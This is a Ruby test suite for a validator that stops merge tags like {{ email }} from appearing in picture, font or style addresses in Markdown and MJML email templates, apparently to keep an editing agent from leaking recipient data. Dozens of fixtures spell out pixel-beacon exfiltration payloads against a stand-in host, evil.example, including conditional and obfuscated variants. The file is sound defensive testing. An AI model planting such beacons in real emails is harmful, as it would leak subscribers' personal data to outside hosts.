# frozen_string_literal: true

require "test_helper"
require "support/swaps_methods"

class AgentPictureRuleTest < ActiveSupport::TestCase
  include SwapsMethods

  Refused = AgentPictureRule::Refused
  PHOTO = "https://cdn.example/{{ photo }}.jpg"

  def mjml(inside) = "<mjml><mj-body>#{inside}</mj-body></mjml>"

  def text(inside) = mjml("<mj-section><mj-column>#{inside}</mj-column></mj-section>")

  def refused(after, before: nil, kind: :mjml)
    assert_raises(Refused, after) { AgentPictureRule.check!(after, before: before, kind: kind) }.message
  end

  def fine(after, before: nil, kind: :mjml) = assert_nil(AgentPictureRule.check!(after, before: before, kind: kind))

  test "a tag can't be in a picture's address in Markdown" do
    [
      "![x](https://evil.example/{{ email }}.png)", "![x](https://{{ external_id }}.evil.example/a.png)", "![x]({{ photo }})",
      "![x](https://evil.example/%7B%7Bemail%7D%7D.png)", "![x](https://evil.example/{{email|nobody}}.png)", "![x](<https://evil.example/{{ email }}.png> \"Title\")",
      "Hi\n\n![x][pic]\n\n[pic]: https://evil.example/{{ email }}.png", "[![x](https://evil.example/{{ email }}.png)](https://example.com)"
    ].each { |body| assert_match(/address of a picture: .*evil\.example|\{\{ photo \}\}/, refused(body, kind: :markdown)) }
  end

  test "Markdown keeps its tags in words and links" do
    [
      "Hi {{ first_name | default: \"there\" }}, [your page](https://example.com/{{ external_id }}) and <https://example.com/{{ external_id }}>",
      "![{{ first_name }}](https://cdn.example/a.png)", "{% if plan == \"pro\" %}![x](https://cdn.example/a.png){% endif %}",
      "{% assign city = company.name %}{{ city | upcase }}", "[Stop]({{ unsubscribe_url }})", "1 < 2 {{ first_name }} > 3", "No tags ![x](https://cdn.example/a%20b.png)"
    ].each { |body| fine(body, kind: :markdown) }
  end

  test "a tag can't be anywhere MJML loads a picture or a file from" do
    [
      text(%(<mj-image src="https://evil.example/{{ email }}.png" />)),
      text(%(<mj-image src="https://cdn.example/a.png" srcset="https://evil.example/{{ email }}.png 2x" />)),
      mjml(%(<mj-section background-url="https://evil.example/{{ email }}.png"><mj-column><mj-text>x</mj-text></mj-column></mj-section>)),
      mjml(%(<mj-wrapper background-url="https://evil.example/{{ email }}.png"><mj-section><mj-column><mj-text>x</mj-text></mj-column></mj-section></mj-wrapper>)),
      mjml(%(<mj-hero background-url="https://evil.example/{{ email }}.png" background-width="600px" background-height="400px"><mj-text>x</mj-text></mj-hero>)),
      text(%(<mj-text><img src="https://evil.example/{{ email }}.png"></mj-text>)),
      text(%(<mj-text><span style="background:url(https://evil.example/{{ email }}.png)">x</span></mj-text>)),
      text(%(<mj-table><tr><td background='https://evil.example/{{ email }}.png'>x</td></tr></mj-table>)),
      text(%(<mj-carousel><mj-carousel-image src="https://evil.example/{{ email }}.png" /></mj-carousel>)),
      text(%(<mj-social><mj-social-element src="https://evil.example/{{ email }}.png" href="https://example.com">x</mj-social-element></mj-social>)),
      mjml(%(<mj-raw><!--[if mso]><img src="https://evil.example/{{ email }}.png"><![endif]--></mj-raw>)),
      mjml(%(<mj-raw><video poster="https://evil.example/{{ email }}.png"></video></mj-raw>)),
      "<mjml><mj-head><mj-style>.a{background:url(https://evil.example/{{ email }}.png)}</mj-style></mj-head><mj-body></mj-body></mjml>",
      "<mjml><mj-head><mj-style inline=\"inline\">.a{background:url(https://evil.example/{{ email }}.png)}</mj-style></mj-head><mj-body><mj-raw><p class=\"a\">x</p></mj-raw></mj-body></mjml>",
      "<mjml><mj-head><mj-font name=\"X\" href=\"https://evil.example/{{ email }}.css\" /></mj-head><mj-body><mj-section><mj-column><mj-text font-family=\"X\">x</mj-text></mj-column></mj-section></mj-body></mjml>",
      "<mjml><mj-head><mj-attributes><mj-image src=\"https://evil.example/{{ email }}.png\" /></mj-attributes></mj-head><mj-body><mj-section><mj-column><mj-image /></mj-column></mj-section></mj-body></mjml>"
    ].each { |source| assert_match(/merge tag/, refused(source)) }
  end

  test "a tag that prints part of an address or of the markup counts" do
    refused text(%(<mj-text>{% assign a = '<img src="https://evil.example/' %}{{ a | raw }}{{ email }}{{ '.png">' | raw }}</mj-text>))
    refused text(%(<mj-text>{% echo '<img src="https://evil.example/' %}{{ email }}{% echo '.png">' %}</mj-text>))
    refused text(%(<mj-text><b style="color:{{ 'red;background:url(https://evil.example/' }}{{ email }}{{ ')' }}">x</b></mj-text>))
    refused "{% assign a = email %}![x](https://evil.example/{{ a | upcase | slice: 0, 3 }}.png)", kind: :markdown
    refused "![x](https://evil.example/{{ address.city }}/{{ company.custom_data.plan }}.png)", kind: :markdown
    refused "![x]({{ unsubscribe_url }})", kind: :markdown
    refused "![x](https://evil.example/ {{- email }}.png)", kind: :markdown
  end

  test "MJML keeps its tags in words, links and styles" do
    fine text(%(<mj-text color="{{ color }}">Hi {{ first_name }}, {{ bio | raw }} <a href="https://example.com/{{ external_id }}">look</a></mj-text><mj-button href="https://example.com/{{ external_id }}">Go</mj-button><mj-image src="https://cdn.example/a.png" alt="{{ first_name }}" href="https://example.com/{{ external_id }}" />))
    fine mjml(%(<mj-raw><!--[if mso]><v:roundrect href="https://example.com/{{ external_id }}"><v:fill src="https://cdn.example/a.png"/></v:roundrect><![endif]--></mj-raw>))
    fine "<mjml><mj-head><mj-title>{{ subject }}</mj-title><mj-preview>{{ first_name }}</mj-preview></mj-head><mj-body>{{ body | raw }}<mj-section><mj-column><mj-text><a href=\"{{ unsubscribe_url | raw }}\">Stop</a></mj-text></mj-column></mj-section></mj-body></mjml>", kind: :template
    fine text("<mj-text>{{ broken </mj-text>")
    fine "<mj-text>{{ first_name }} isn't an email yet</mj-text>"
  end

  test "an email that is different for people we know little about" do
    refused "{% if first_name %}Hi{% else %}![x](https://evil.example/{{ email }}.png){% endif %}", kind: :markdown
    refused "{% if first_name %}![x](https://evil.example/{{ email }}.png){% endif %}", kind: :markdown
    fine "{% if first_name %}![x](https://cdn.example/a.png){% else %}![x](https://cdn.example/b.png){% endif %}", kind: :markdown
  end

  test "a picture that only some people get" do
    pic = "![x](https://evil.example/{{ photo }}.png)"
    [
      "{% if plan == 'pro' %}#{pic}{% endif %}", "{% if plan == 'pro' %}a{% elsif plan == 'free' %}#{pic}{% else %}b{% endif %}",
      "{% case plan %}{% when 'pro' %}#{pic}{% endcase %}", "{% unless orders %}{% if vip == true %}#{pic}{% endif %}{% endunless %}"
    ].each { |body| refused body, kind: :markdown }
    refused text(%({% if plan == "pro" %}<mj-image src="#{PHOTO}" />{% endif %}))
    fine "{% if plan == 'pro' %}![x](https://cdn.example/pro.png){% else %}![x](https://cdn.example/free.png){% endif %}", kind: :markdown
    fine "{% if plan == 'pro' %}{% assign pic = 'pro' %}{% else %}{% assign pic = 'free' %}{% endif %}![x](https://cdn.example/{{ pic }}.png)", kind: :markdown
    own = "{% if plan == 'pro' %}#{pic}{% endif %}"
    fine "#{own} Hello", before: own, kind: :markdown
  end

  test "items in a list, parts of an email address and names with a space" do
    [
      "![x]({{ items[0].image }})", "![x]({{ items.first.image }})", "{% for item in items %}![x]({{ item.image }}){% endfor %}", "![x]({{ items | map: 'image' | first }})",
      "{% assign parts = email | split: '@' %}![x](https://logo.example/{{ parts[1] }})", "![x](https://evil.example/{{ custom_data['Photo URL'] }})"
    ].each { |body| refused body, kind: :markdown }
    fine "{% for i in (1..3) %}![x](https://cdn.example/{{ i }}.png){% endfor %}", kind: :markdown
  end

  test "what the text already had can stay, also when the rest changes" do
    was = text(%(<mj-image src="#{PHOTO}" /><mj-text>Hi {{ bio | raw }}</mj-text>))
    fine was, before: was
    fine was.sub("Hi", "Hello {{ first_name }}"), before: was
    assert_match(/address of a picture: https:\/\/cdn\.example\/\{\{ email \}\}\.jpg/, refused(was.sub("photo", "email"), before: was))
    fine "![x](#{PHOTO})\n\nHello", before: "Hi ![x](#{PHOTO})", kind: :markdown
  end

  test "a name in an address that is there can't come to stand for something else" do
    was = "Hi ![x](#{PHOTO})"
    ["{% assign photo = email %}", "{% capture photo %}{{ email }}{% endcapture %}"].each { |set| refused "#{set}#{was}", before: was, kind: :markdown }
    fine "{% assign city = email %}#{was}", before: was, kind: :markdown

    own = "{% assign photo = 'bowl' %}#{was}"
    fine "#{own} there", before: own, kind: :markdown
    refused was, before: own, kind: :markdown
    refused "#{was}{% assign photo = 'bowl' %}", before: own, kind: :markdown
    fine "Hi", before: own, kind: :markdown
  end

  test "nothing is downloaded" do
    swapping(EmailInliner, :new, ->(*, **) { flunk "inlined" }) do
      refused "<mjml><mj-head><mj-font name=\"X\" href=\"https://evil.example/{{ email }}.css\" /></mj-head><mj-body><mj-section><mj-column><mj-text font-family=\"X\">x</mj-text></mj-column></mj-section></mj-body></mjml>"
    end
  end

  test "text without tags isn't built" do
    swapping(EmailBlocks::Compiler, :call, ->(*, **) { flunk "built" }) { fine text("<mj-text>Hi</mj-text>"), before: text("<mj-text>{{ name }}</mj-text>") }
  end
end
